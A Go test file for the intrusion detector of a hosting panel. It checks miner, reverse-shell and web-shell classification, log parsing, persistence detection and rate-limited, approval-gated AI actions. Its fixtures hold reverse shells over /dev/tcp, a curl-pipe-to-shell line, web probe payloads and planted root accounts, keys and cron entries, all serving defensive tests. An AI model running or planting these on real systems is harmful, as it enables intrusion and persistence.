package guard

import (
	"io"
	"log/slog"
	"net/netip"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"xpanel/pkg/agentproto"
)

func testGuard() *Guard {
	return &Guard{log: slog.New(slog.NewTextHandler(io.Discard, nil)), now: time.Now, told: map[string]time.Time{}, errs: map[string]string{},
		actions: map[string]*agentproto.GuardAction{}, st: state{Reported: map[string]string{}, KnownIPs: map[string]int64{}}, fails: newCounter(30 * time.Minute)}
}

func TestClassify(t *testing.T) {
	fpm := Proc{PID: 10, PPID: 1, Comm: "php-fpm8.3", Exe: "/usr/sbin/php-fpm8.3"}
	cases := []struct {
		name string
		p    Proc
		kind string
	}{
		{"miner by name", Proc{Exe: "/home/a/www/xmrig", Comm: "xmrig", User: "a"}, "miner"},
		{"miner renamed, by pool", Proc{Exe: "/home/a/tmp/php", Comm: "php", Cmd: "php -o stratum+tcp://p:3333", User: "a"}, "miner"},
		{"deleted miner", Proc{Exe: "/tmp/kinsing (deleted)", Comm: "x", User: "a"}, "miner"},
		{"shell on a socket", Proc{Exe: "/usr/bin/dash", Comm: "sh", Cmd: "sh -i", Socket: true, User: "a"}, "reverse_shell"},
		{"bash /dev/tcp", Proc{Exe: "/usr/bin/bash", Comm: "bash", Cmd: "bash -c bash -i >& /dev/tcp/1.2.3.4/9 0>&1", User: "a"}, "reverse_shell"},
		{"shell over /dev/tcp by descriptor", Proc{Exe: "/usr/bin/bash", Comm: "bash", Cmd: "bash -c exec 5<>/dev/tcp/1.2.3.4/9; sh <&5 >&5", User: "a"}, "reverse_shell"},
		{"waits for a port", Proc{Exe: "/usr/bin/bash", Comm: "bash", Cmd: "bash -c until echo > /dev/tcp/127.0.0.1/5432; do sleep 1; done", User: "a"}, ""},
		{"asks for a port", Proc{Exe: "/usr/bin/bash", Comm: "bash", Cmd: "bash -c </dev/tcp/db/3306"}, ""},
		{"root from tmp", Proc{Exe: "/tmp/x", UID: 0, Comm: "x"}, "temp_exec"},
		{"service from shm", Proc{Exe: "/dev/shm/x", UID: 33, Comm: "x"}, "temp_exec"},
		{"php downloads and runs", Proc{PPID: 10, Exe: "/usr/bin/dash", Comm: "sh", Cmd: "sh -c curl http://e/x|sh", User: "a"}, "web_shell"},
		{"cron downloads and runs", Proc{PPID: 1, Exe: "/usr/bin/dash", Comm: "sh", Cmd: "sh -c curl http://e/x|sh", User: "a"}, ""},
		{"admin greps the word", Proc{Exe: "/usr/bin/grep", Comm: "grep", Cmd: "grep stratum+tcp:// /var/log/x"}, ""},
		{"admin edits a file named so", Proc{Exe: "/usr/bin/python3.13", Comm: "python3", Cmd: "python3 xmrig-report.py"}, ""},
		{"normal php", fpm, ""},
		{"node app", Proc{Exe: "/usr/local/node/bin/node", Comm: "node", Cmd: "node server.js", User: "a"}, ""},
		{"wp-cron shell", Proc{PPID: 10, Exe: "/usr/bin/dash", Comm: "sh", Cmd: "sh -c /usr/sbin/sendmail -t -i", User: "a"}, ""},
	}
	for _, c := range cases {
		c.p.PID = 99
		if k, _, _ := classify(c.p, map[int]Proc{10: fpm, 99: c.p}); k != c.kind {
			t.Errorf("%s: got %q, want %q", c.name, k, c.kind)
		}
	}
}

// A service's output is a unix socket to the journal, not a connection.
func TestNetSocket(t *testing.T) {
	dir := t.TempDir()
	if err := os.MkdirAll(filepath.Join(dir, "net"), 0o755); err != nil {
		t.Fatal(err)
	}
	tcp := "  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode\n" +
		"   0: 010200C0:C350 460200C0:115C 01 00000000:00000000 00:00000000 00000000  1000        0 4242 1 0000000000000000 20 4 30 10 -1\n"
	if err := os.WriteFile(filepath.Join(dir, "net", "tcp"), []byte(tcp), 0o644); err != nil {
		t.Fatal(err)
	}
	if !netSocket(dir, "4242") || netSocket(dir, "1000") || netSocket(dir, "77") {
		t.Error("wrong socket kind")
	}
}

func TestTree(t *testing.T) {
	all := map[int]Proc{1: {PID: 1}, 5: {PID: 5, PPID: 1}, 6: {PID: 6, PPID: 5}, 7: {PID: 7, PPID: 6}, 8: {PID: 8, PPID: 1}}
	got := tree(5, all)
	if len(got) != 3 || got[2] != 5 {
		t.Fatalf("%v", got)
	}
}

func TestParseAccess(t *testing.T) {
	line := `203.0.113.9 - - [23/Dec/2026:06:15:49 +0700] "GET /.env HTTP/1.1" 404 146 "-" "x \"GET /ok HTTP/1.1\" 200 "`
	h, ok := parseAccess(line)
	if !ok || h.ip != "203.0.113.9" || h.path != "/.env" || h.status != 404 || !isProbe(h) {
		t.Fatalf("%+v %v", h, ok)
	}
	for path, want := range map[string]bool{"/.env": true, "/.git/config": true, "/a?x=../../../etc/passwd": true, "/?q=1+UNION+SELECT+2": true,
		"/?x=${jndi:ldap://a}": true, "/": false, "/wp-login.php": false, "/blog/environment": false, "/select-union-tours": false,
		"/shop/my.shell.phpx": false, "/.well-known/acme-challenge/a": false} {
		if isProbe(hit{path: path, status: 200}) != want {
			t.Errorf("%s: want %v", path, want)
		}
	}
}

func TestParseSSH(t *testing.T) {
	e, ok := parseSSH("Accepted publickey for root from 203.0.113.5 port 4022 ssh2: ED25519 SHA256:abc")
	if !ok || !e.ok || e.user != "root" || e.ip != "203.0.113.5" {
		t.Fatalf("%+v", e)
	}
	// The user name is the attacker's text: it must not name another address
	// or pass for a success.
	e, ok = parseSSH("Failed password for invalid user root from 8.8.8.8 port 1 ssh2 from 203.0.113.7 port 99 ssh2")
	if !ok || e.ok || e.ip != "203.0.113.7" {
		t.Fatalf("spoofed: %+v %v", e, ok)
	}
	if _, ok := parseSSH("Invalid user Accepted password for root from 8.8.8.8 port 1 ssh2 from 203.0.113.7 port 9"); ok {
		t.Fatal("taken for a login")
	}
}

func TestSSHLogin(t *testing.T) {
	now := time.Now()
	g := testGuard()
	g.sshLogin(login{ok: true, user: "root", ip: "203.0.113.1", method: "password"}, "", now)
	if len(g.events) != 1 || g.events[0].Kind != "ssh_login" || g.events[0].Severity != "high" {
		t.Fatalf("%+v", g.events)
	}
	g.told = map[string]time.Time{}
	g.sshLogin(login{ok: true, user: "root", ip: "203.0.113.1", method: "password"}, "", now)
	if len(g.events) != 1 {
		t.Fatal("a known address is told again")
	}
	for i := 0; i < 6; i++ {
		g.sshLogin(login{user: "root", ip: "203.0.113.1"}, "", now)
	}
	g.sshLogin(login{ok: true, user: "root", ip: "203.0.113.1", method: "password"}, "", now)
	if len(g.events) != 2 || g.events[1].Severity != "critical" {
		t.Fatalf("break-in missed: %+v", g.events)
	}
	g.cfg.Trusted = []string{"198.51.100.0/24"}
	g.sshLogin(login{ok: true, user: "root", ip: "198.51.100.9", method: "password"}, "", now)
	if len(g.events) != 2 {
		t.Fatal("trusted address reported")
	}
}

func TestProtected(t *testing.T) {
	g := testGuard()
	g.cfg.Trusted, g.cfg.AdminIPs = []string{"198.51.100.0/24"}, []string{"203.0.113.77"}
	for ip, no := range map[string]bool{"127.0.0.1": true, "::1": true, "198.51.100.4": true, "::ffff:203.0.113.77": true, "104.16.1.1": true,
		"2606:4700::1": true, "nonsense": true, "0.0.0.0": true, "203.0.113.78": false, "2001:db8::1": false} {
		if (g.protected(ip) != "") != no {
			t.Errorf("%s: %q", ip, g.protected(ip))
		}
	}
}

func TestGateways(t *testing.T) {
	got := gateways("Iface\tDestination\tGateway\nens192\t00000000\t010200C0\t0003\nens192\t000200C0\t00000000\t0001\n")
	if len(got) != 1 || got[0] != netip.MustParseAddr("192.0.2.1") {
		t.Fatalf("%v", got)
	}
}

func TestTailer(t *testing.T) {
	f := filepath.Join(t.TempDir(), "a.log")
	put := func(s string) { _ = os.WriteFile(f, []byte(s), 0o600) }
	tl := tailer{pos: map[string]int64{}}
	var got []string
	read := func(first bool) string {
		got = nil
		_ = tl.lines(f, first, func(l string) { got = append(got, l) })
		return strings.Join(got, ",")
	}
	put("old\n")
	if s := read(true); s != "" {
		t.Fatalf("history read: %q", s)
	}
	put("old\nnew\nhal")
	if s := read(false); s != "new" {
		t.Fatalf("%q", s)
	}
	put("old\nnew\nhalf\n")
	if s := read(false); s != "half" {
		t.Fatalf("%q", s)
	}
	put("r\n") // rotated
	if s := read(false); s != "r" {
		t.Fatalf("%q", s)
	}
}

func TestCounter(t *testing.T) {
	c := newCounter(time.Minute)
	t0 := time.Now()
	c.add("a", 5, t0)
	if n := c.add("a", 2, t0.Add(30*time.Second)); n != 7 {
		t.Fatal(n)
	}
	if n := c.add("a", 1, t0.Add(80*time.Second)); n != 3 {
		t.Fatal(n)
	}
	c.prune(t0.Add(time.Hour))
	if len(c.b) != 0 {
		t.Fatal("not pruned")
	}
}

func TestQuickDiff(t *testing.T) {
	root := t.TempDir()
	put := func(p, s string) {
		p = filepath.Join(root, p)
		_ = os.MkdirAll(filepath.Dir(p), 0o755)
		_ = os.WriteFile(p, []byte(s), 0o600)
	}
	key := "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIJvC"
	pw := "root:x:0:0:root:/root:/bin/bash\ncust:x:1000:1000:xpanel:/home/cust:/usr/sbin/nologin\n"
	put("etc/passwd", pw)
	put("root/.ssh/authorized_keys", "# c\n"+key+"AAAA admin@pc\n")
	put("etc/systemd/system/xpanel-api.service", "x")
	base := collectQuick(root)
	if len(diff(base, collectQuick(root))) != 0 {
		t.Fatal("differs from itself")
	}
	put("etc/passwd", pw+"toor:x:0:0::/root:/bin/sh\n")
	put("root/.ssh/authorized_keys", key+"AAAA admin@pc\ncommand=\"x\" "+key+"BBBB evil\n")
	put("etc/systemd/system/dbus-helper.service", "[Service]\nExecStart=/tmp/x")
	// Named like the panel's own: only the customers' jobs are.
	put("etc/systemd/system/xpanel-cron-cust-1.service", "[Service]\nUser=cust\nExecStart=/bin/sh x")
	put("etc/systemd/system/xpanel-cron-cust-1.timer", "x")
	put("etc/systemd/system/xpanel-php8.4@.service", "[Service]\nExecStart=/usr/sbin/php-fpm8.4 --nodaemonize --fpm-config /etc/xpanel/php/8.4/%i.conf\nExecReload=/bin/kill -USR2 $MAINPID\n")
	put("etc/ld.so.preload", "/tmp/x.so")
	put("etc/cron.d/.sys", "* * * * * root /tmp/x")
	got := map[string]bool{}
	for _, c := range diff(base, collectQuick(root)) {
		class, _, _ := strings.Cut(c.key, ":")
		got[class] = true
		if e := changeEvent(c); e.Detail == "" || e.Severity == "" {
			t.Errorf("no text for %s", c.key)
		}
	}
	for _, want := range []string{"uid0", "sshkey", "unit", "preload", "cron"} {
		if !got[want] {
			t.Errorf("missed %s", want)
		}
	}
	if len(got) != 5 {
		t.Errorf("extra: %v", got)
	}
	base = collectQuick(root)
	put("etc/systemd/system/xpanel-api.service", "y")
	put("etc/systemd/system/xpanel-evil.service", "[Service]\nExecStart=/tmp/x")
	put("etc/systemd/system/xpanel-cron-a-1.service", "[Service]\nUser=root\nExecStart=/tmp/x")
	put("etc/systemd/system/xpanel-cron-a-2.service", "[Service]\nUser=cust\nExecStart=+/tmp/x")
	put("etc/systemd/system/xpanel-cron-a-3.service", "[Service]\nUser=cust\nUser=\nExecStart=/tmp/x")
	put("etc/systemd/system/xpanel-php8.4@.service", "[Service]\nExecStartPre=/tmp/x\nExecStart=/usr/sbin/php-fpm8.4 --nodaemonize --fpm-config /etc/xpanel/php/8.4/%i.conf\n")
	if l := diff(base, collectQuick(root)); len(l) != 6 {
		t.Errorf("disguised units: %v", l)
	}
}

func TestParseVerify(t *testing.T) {
	out := "??5??????   /usr/sbin/sshd\n??5?????? c /etc/ssh/ssh_config\nmissing     /usr/share/doc/x\nmissing     /usr/bin/ls\n"
	if got := parseVerify(out); strings.Join(got, ",") != "/usr/sbin/sshd,/usr/bin/ls" {
		t.Fatalf("%v", got)
	}
}

func TestQueue(t *testing.T) {
	out := `{"queue_name":"deferred","queue_id":"4bX1Yz","sender":"a@x.vn"}
{"queue_name":"hold","queue_id":"4bX1Za","sender":"a@x.vn"}
{"queue_name":"deferred","queue_id":"-H","sender":"a@x.vn"}
{"queue_name":"deferred","queue_id":"4bX1Zb","sender":"MAILER-DAEMON"}`
	if n := countQueue(out); n["a@x.vn"] != 2 || len(n) != 1 {
		t.Fatal(n)
	}
	if ids := queueIDs(out, "a@x.vn", true); len(ids) != 1 || ids[0] != "4bX1Yz" {
		t.Fatal(ids)
	}
	if ids := queueIDs(out, "a@x.vn", false); len(ids) != 1 || ids[0] != "4bX1Za" {
		t.Fatal(ids)
	}
}

func TestActLimits(t *testing.T) {
	stateDir = t.TempDir()
	g := testGuard()
	g.saved = map[string]string{}
	g.cfg = agentproto.GuardConfig{Enabled: true, Mode: agentproto.GuardApprove}
	ctx := t.Context()
	for _, a := range []agentproto.GuardAction{
		{Kind: agentproto.GuardBlockEgress, User: "x", By: "ai"},   // strong needs auto mode
		{Kind: agentproto.GuardBanIP, IP: "203.0.113.4", By: "me"}, // nobody decided
		{Kind: "run_command", By: "admin"},                         // not in the catalogue
		{Kind: agentproto.GuardBanIP, IP: "127.0.0.1", By: "admin"},
		{Kind: agentproto.GuardLimitSite, Domain: "a;b", By: "admin"},
		{Kind: agentproto.GuardStopUnit, Unit: "../x.service", By: "admin"},
		{Kind: agentproto.GuardStopUnit, Unit: "xpanel-api.service", By: "admin"},
		{Kind: agentproto.GuardHoldMail, Sender: "-x", By: "admin"},
	} {
		if _, err := g.Act(ctx, a); err == nil {
			t.Errorf("allowed: %+v", a)
		}
	}
	g.base = &Baseline{Items: map[string]string{"sshkey:root:SHA256:a": "me"}}
	if _, err := g.Act(ctx, agentproto.GuardAction{Kind: agentproto.GuardDisableKey, Key: "sshkey:root:SHA256:a", By: "admin"}); err == nil {
		t.Error("a key of the baseline was disabled")
	}
	for i := 0; i < maxPerHour; i++ {
		g.recent = append(g.recent, time.Now())
	}
	if _, err := g.do(ctx, agentproto.GuardAction{Kind: agentproto.GuardKillProcess, By: "ai"}); err == nil || len(g.events) != 1 || g.events[0].Kind != "paused" {
		t.Errorf("not paused: %v %+v", err, g.events)
	}
}

func TestReportRepeats(t *testing.T) {
	stateDir = t.TempDir()
	g := testGuard()
	g.cfg.Mode = agentproto.GuardApprove
	ban := agentproto.GuardAction{Kind: agentproto.GuardBanIP, IP: "203.0.113.4", Seconds: 3600}
	ev := agentproto.GuardEvent{Kind: "web_scan", Severity: "low", Key: "ip:203.0.113.4"}
	// In effect already: nothing is added.
	g.actions["a"] = &agentproto.GuardAction{ID: "a", Kind: ban.Kind, IP: ban.IP, At: time.Now()}
	g.emit(ev)
	g.report(t.Context(), ev, ban)
	if len(g.events) != 1 || len(g.actions) != 1 {
		t.Fatalf("%+v", g.events)
	}
	// Undone by a person: not done again for an hour.
	now, later := time.Now(), time.Now().Add(time.Hour)
	g.actions["a"].Undone, g.actions["a"].Expires = &now, &later
	if !g.undoneLately(ban) {
		t.Fatal("the undo is ignored")
	}
	// Bans used up by a botnet leave the rest alone.
	for i := 0; i < maxBansHour; i++ {
		g.bans = append(g.bans, now)
	}
	if !g.exhausted(ban) || g.exhausted(agentproto.GuardAction{Kind: agentproto.GuardHoldMail, By: "reflex"}) {
		t.Fatal("wrong allowance")
	}
	for i := 0; i < maxPerHour; i++ {
		g.recent = append(g.recent, now)
	}
	if g.exhausted(agentproto.GuardAction{Kind: agentproto.GuardKillProcess, By: "reflex"}) || !g.exhausted(agentproto.GuardAction{Kind: agentproto.GuardKillProcess, By: "ai"}) {
		t.Fatal("wrong allowance for processes")
	}
}

func TestEditKeys(t *testing.T) {
	home := t.TempDir()
	f := filepath.Join(home, ".ssh", "authorized_keys")
	_ = os.MkdirAll(filepath.Dir(f), 0o700)
	good, evil := "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIJvCAAAA me", "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIJvCBBBB evil"
	_ = os.WriteFile(f, []byte(good+"\n"+evil+"\n"), 0o600)
	k, _ := parseKey(evil)
	got, err := editKeys(home, f, func(l string) bool { x, ok := parseKey(l); return ok && x.fp == k.fp }, nil)
	if err != nil || len(got) != 1 || got[0] != evil {
		t.Fatal(got, err)
	}
	if b, _ := os.ReadFile(f); string(b) != good+"\n" {
		t.Fatalf("%q", b)
	}
	if _, err := editKeys(home, f, nil, got); err != nil {
		t.Fatal(err)
	}
	if b, _ := os.ReadFile(f); string(b) != good+"\n"+evil+"\n" {
		t.Fatalf("%q", b)
	}
}

func TestRules(t *testing.T) {
	if limitConf(nil) != "" || !strings.Contains(limitConf([]string{"a.vn"}), "    a.vn $binary_remote_addr;") {
		t.Error("limit config")
	}
	if r := egressRules(nil); strings.Contains(r, "chain") {
		t.Error("empty egress still has rules")
	}
	if r := egressRules([]string{"1001"}); !strings.Contains(r, "skuid { 1001 }") {
		t.Error(r)
	}
}

func TestFlooded(t *testing.T) {
	if flooded(20000, 900, 40, 0.8, 4) {
		t.Error("a popular website is taken for an attack")
	}
	if !flooded(20000, 900, 40, 9, 4) || !flooded(20000, 900, 5000, 0.8, 4) || flooded(5000, 900, 5000, 9, 4) || flooded(20000, 3, 5000, 9, 4) {
		t.Error("wrong decision")
	}
}

func TestEmit(t *testing.T) {
	g := testGuard()
	if g.emit(agentproto.GuardEvent{Kind: "a", Key: "k", Detail: "x\x1b[31m\u202ey"}) == nil || g.events[0].Detail != "x[31my" {
		t.Fatalf("%+v", g.events)
	}
	if g.emit(agentproto.GuardEvent{Kind: "a", Key: "k"}) != nil {
		t.Fatal("repeat within the hour")
	}
}

// Only what a panel action itself changed is taken over.
func TestPanelAction(t *testing.T) {
	oldState, oldRoot := stateDir, root
	stateDir, root = t.TempDir(), t.TempDir()
	defer func() { stateDir, root = oldState, oldRoot }()
	put := func(name string) {
		f := filepath.Join(root, "etc/cron.d", name)
		if err := os.MkdirAll(filepath.Dir(f), 0o755); err != nil {
			t.Fatal(err)
		}
		if err := os.WriteFile(f, []byte(name), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	g := New(slog.New(slog.DiscardHandler))
	g.base = newBaseline(collectQuick(root))
	put("evil")
	g.PanelAction(func() { put("panel") })
	if _, ok := g.base.Items["cron:/etc/cron.d/panel"]; !ok {
		t.Error("the panel's own change was not taken over", g.base.Items)
	}
	if _, ok := g.base.Items["cron:/etc/cron.d/evil"]; ok {
		t.Error("an earlier change was hidden by a panel action")
	}
	func() {
		defer func() { _ = recover() }()
		g.PanelAction(func() { panic("x") })
	}()
	if g.busy.Load() != 0 {
		t.Error("the guard stays blind after a panic")
	}
}
